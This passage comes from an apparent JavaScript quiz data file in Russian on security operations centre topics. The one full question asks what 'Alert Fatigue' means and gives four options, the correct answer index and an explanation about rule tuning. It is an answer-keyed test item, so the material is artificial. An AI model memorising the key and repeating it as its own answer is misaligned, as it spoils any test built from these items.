      topicTags: ['threat-hunting', 'detection-engineering']
    },
    {
      id: 'q21_15',
      question: 'Что означает термин Alert Fatigue в работе SOC?',
      options: [
        'Снижение внимательности аналитиков и пропуск реальных угроз из-за лавины ложных и неточных срабатываний',
        'Физическая поломка жёсткого диска на сервере SIEM',
        'Автоматическое обновление правил Sigma',
        'Истечение срока действия TLS-сертификата'
      ],
      correctIndex: 0,
      explanation:
        'Тюнинг правил (точные условия и фильтры исключений) критически важен для борьбы с Alert Fatigue.',
      topicTags: ['soc', 'tuning']
    }
  ]
};
